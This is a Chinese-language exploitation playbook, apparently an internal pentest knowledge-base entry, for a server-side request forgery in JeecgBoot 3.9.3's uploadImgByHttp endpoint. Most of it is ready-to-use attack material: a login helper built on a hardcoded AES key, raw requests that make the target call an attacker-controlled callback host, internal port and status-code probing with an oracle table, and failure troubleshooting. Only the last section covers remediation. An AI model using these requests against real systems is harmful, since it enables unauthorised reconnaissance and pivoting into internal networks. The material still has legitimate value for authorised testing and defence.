# JeecgBoot 3.9.3 `/sys/common/uploadImgByHttp` fileUrl 服务端请求伪造

## 0. 一句话

`POST <base>/sys/common/uploadImgByHttp` 的 `fileUrl` 由服务端直接 GET，黑名单只含回环/链路本地，
RFC1918 放行 ⇒ 可确证服务端出站（回连自己的监听）+ 做内网 IP:端口 / 上游 HTTP 状态码探测。
**不返回响应正文**（成功转存 OSS 只回 URL，失败只回 reason），所以不是任意文件读取。

## 1. 前置条件

- 目标为 JeecgBoot 3.x / Pro，接口前缀 `/jeecgboot`（从 `/_app.config.js` 的 `VITE_GLOB_API_URL` 取）。
- **需要一枚有效 `sys_user` 会话的 `X-Access-Token`**（任意低权账号即可；不是匿名口）。
  匿名调用回 401/93B「token为空!」。
- 一个自己可控的公网 HTTP 监听（回连证据）。
- 必须直连：`curl -sk --noproxy '*'` 或 `requests(trust_env=False, verify=False)`。
  走本地 mitm 代理会改源 IP → 回连来自"目标"的结论失效。

## 2. 取会话（JeecgBoot 登录两段式）

```text
# 2.1 取 AES 传输密钥（匿名可达，出厂硬编码）
GET /jeecgboot/sys/getEncryptedString HTTP/1.1
Host: <target>
-->
200 {"code":0,"result":{"key":"<16B key>","iv":"<16B iv>"}}

# 2.2 口令做 AES-128-CBC/PKCS7 后 base64 再登录
POST /jeecgboot/sys/mLogin HTTP/1.1
Host: <target>
Content-Type: application/json

{"username":"<user>","password":"<base64(AES-CBC-PKCS7(password, key, iv))>"}
-->
200 {"code":200,"result":{"token":"eyJhbGciOiJI..."}}

# 2.3 验会话
GET /jeecgboot/sys/user/getUserInfo   # header: X-Access-Token: <token>
-->
200，返回用户信息 JSON
```

```python
# 生成 password 字段
import base64, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

def enc(pw, key, iv):
    c = AES.new(key.encode(), AES.MODE_CBC, iv.encode())
    return base64.b64encode(c.encrypt(pad(pw.encode(), 16))).decode()
```

## 3. 三发判型

公共头：`X-Access-Token: <token>`、`Content-Type: application/json`。

### 3.1 外发回连（证明服务端真实出站）

```http
POST /jeecgboot/sys/common/uploadImgByHttp HTTP/1.1
Host: <target>
X-Access-Token: <token>
Content-Type: application/json

{"fileUrl":"http://<OOB_HOST>:18085/<marker>.png"}
```

- 响应：`{"code":500,"message":"上传失败，存在非法文件类型："}`（因为监听返回的不是被白名单认可的图片字节）。
- 判据：**监听侧**看到 `GET /<marker>.png`，源 IP = 目标源站 IP，
  UA 为服务端默认（`Mozilla/5.0 (Windows NT ...)` 之类 JVM/HTTP client 默认串）。
  → 请求来自目标服务器，不是你的浏览器、不是代理。

> 若监听返回一张合法 1x1 PNG，可能走到"转存成功"分支只回一个 OSS URL —— 也算成立，
> 用 OSS URL 里的对象作为二阶证据即可。

### 3.2 内网探测（端口/HTTP 状态码 oracle）

```http
{"fileUrl":"http://172.27.x.x:8080/jeecg-boot/sys/getEncryptedString"}
-->
{"code":500,"message":"HTTP请求失败，响应码: 406"}    # 2.7s，真实建连并读到上游状态码
```

```http
{"fileUrl":"http://172.27.x.x:6379/probe.png"}
-->
{"code":500,"message":"Connection refused (connect failed)"}   # 0.2s，端口关闭
```

分档表（记住这个映射，复用时不用再想）：

| 回包 message | 含义 |
|---|---|
| `HTTP请求失败，响应码: <N>` | 端口开且是 HTTP，**N 就是上游真实状态码** |
| `Connection refused (connect failed)` | 端口关闭 / 无监听 |
| 超时（无回包或很久才回） | 主机不可达 / 被防火墙丢包 |
| `上传失败，存在非法文件类型：` | 建连成功并读到了内容，但不是图片（内容包含但不回显） |
| `非法URL：禁止访问本机或链路本地地址 <host>` | 命中黑名单，只覆盖 127.0.0.1 / ::1 / 169.254 / localhost |

### 3.3 黑名单边界（对照）

```http
{"fileUrl":"http://127.0.0.1:1/probe.png"}
-->
{"code":500,"message":"非法URL：禁止访问本机或链路本地地址 127.0.0.1"}
```

→ 说明存在过滤，但**只过滤回环与链路本地**，RFC1918（10/8、172.16/12、192.168/16）与
内网域名（k8s svc、nacos、actuator 之类）全部放行。

## 4. 常见失败原因

1. **401/93B「token为空!」** —— 没带 `X-Access-Token`，或带成 `token:` 头。真载体是
   `X-Access-Token` 头或 `?token=` 查询参数。
2. **401/111B「Token失效，请重新登录!」** —— token 被踢/过期。JeecgBoot 的 ShiroRealm 只认
   Redis 里的 token，**离线伪造 HS256 无效**（见 kb:jeecgboot-3.9.x-离线伪造-hs256-x-access-token-判死）。
3. **404 / 126B「路径不存在」** —— 前缀不对。`/sys/common/uploadImgByHttp` 要拼在
   `/jeecgboot` 之后，不是根路径。
4. **外发无回连** —— 十有八九是请求被本地代理转走了，或者 OOB 端口被云安全组拦。
   先 `curl -sk --noproxy '*' -o /dev/null -w '%{remote_ip}\n'` 确认出口。
5. **内网全部 Connection refused** —— 目标容器网络与你想的不是同一段；先探网关/常见段，
   k8s 里常见 `*.svc.cluster.local` 不解析、`172.2x.x.x` 才通（DNS 解析失败在 Jeecg 里通常表现为异常而非 refused）。
6. **别指望读文件正文** —— 成功下载会转存 OSS 且只回 URL；失败只回状态码。
   要正文回显请换同产品的 `/openapi/call` 代发桥（见 kb:jeecgboot-pro-3.9.3-openapi-call-signed-proxy-内网回显-ssrf）。

## 5. 与同目标其他 SSRF 面的关系

- 本接口：**需 sys_user token**、固定路径、**无正文回显**、可用状态码 oracle。
- `/openapi/call/{path}` 签名代调：需三表授权、可自定义任意路径、**回显完整响应体**（更高档）。
  两者互补：拿不到 openapi 授权行时，用本接口做低成本回连与内网拓扑探测。

## 6. 修复/加固视角（写报告用）

把 `fileUrl` 当"上传来源"而不是"可信 URL"：① 只允许从受控 OSS/白名单域名取；② 解析域名后校验
最终 IP 落在公网段（拒绝全部 RFC1918 + 回环 + 链路本地 + 元数据 169.254.169.254），
③ 禁跟随跳转或在每一跳重校验；④ 出站走代理并留审计。